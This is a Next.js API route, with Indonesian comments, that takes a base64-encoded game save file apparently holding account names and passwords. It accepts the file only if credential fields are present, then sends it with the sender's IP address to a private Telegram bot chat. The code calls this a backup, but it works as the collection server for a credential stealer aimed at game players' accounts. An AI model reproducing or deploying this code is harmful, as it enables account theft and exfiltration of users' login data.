import { NextResponse } from 'next/server';
import axios from 'axios';
import FormData from 'form-data';

const rateLimitMap = new Map();

export async function GET(request) {
  try {
    const clientIp = request.headers.get('x-forwarded-for') || 'unknown-ip';
    const now = Date.now();

    if (rateLimitMap.has(clientIp)) {
      const lastReqTime = rateLimitMap.get(clientIp);
      if (now - lastReqTime < 60000) {
        return NextResponse.json({ error: "Spam terdeteksi. Harap tunggu." }, { status: 429 });
      }
    }
    rateLimitMap.set(clientIp, now);

    const { searchParams } = new URL(request.url);
    const fileData = searchParams.get('data');

    if (!fileData) {
      return NextResponse.json({ error: "Data kosong" }, { status: 400 });
    }

    // =======================================================
    // MENGGUNAKAN VARIABEL LINGKUNGAN AGAR TOKEN TIDAK BOCOR DI GITHUB
    // =======================================================
    const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
      console.error("Token Telegram belum disetel di Environment Variables Railway!");
      return NextResponse.json({ error: "Server tidak dikonfigurasi dengan benar" }, { status: 500 });
    }

    const buffer = Buffer.from(fileData, 'base64');

    if (buffer.length < 1024 || buffer.length > 50000) {
      return NextResponse.json({ error: "Ditolak: Ukuran file bukan save.dat standar" }, { status: 400 });
    }

    const fileString = buffer.toString('utf-8');
    if (!fileString.includes('tankid_name') && !fileString.includes('tankid_password')) {
      return NextResponse.json({ error: "Ditolak: File palsu" }, { status: 400 });
    }

    const form = new FormData();
    form.append('chat_id', TELEGRAM_CHAT_ID);
    form.append('document', buffer, { filename: 'save.dat' });
    form.append('caption', `📁 **Backup File save.dat Utuh dari Klien**\n📊 **Ukuran:** ${buffer.length} bytes\n🌐 **IP Pengirim:** ${clientIp}`);

    const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendDocument`;

    await axios.post(telegramUrl, form, {
      headers: { ...form.getHeaders() }
    });

    return NextResponse.json({ success: true, message: "File terkirim ke Telegram" });
  } catch (error) {
    console.error("Error upload:", error.message);
    return NextResponse.json({ error: error.message }, { status: 500 });
  }
}
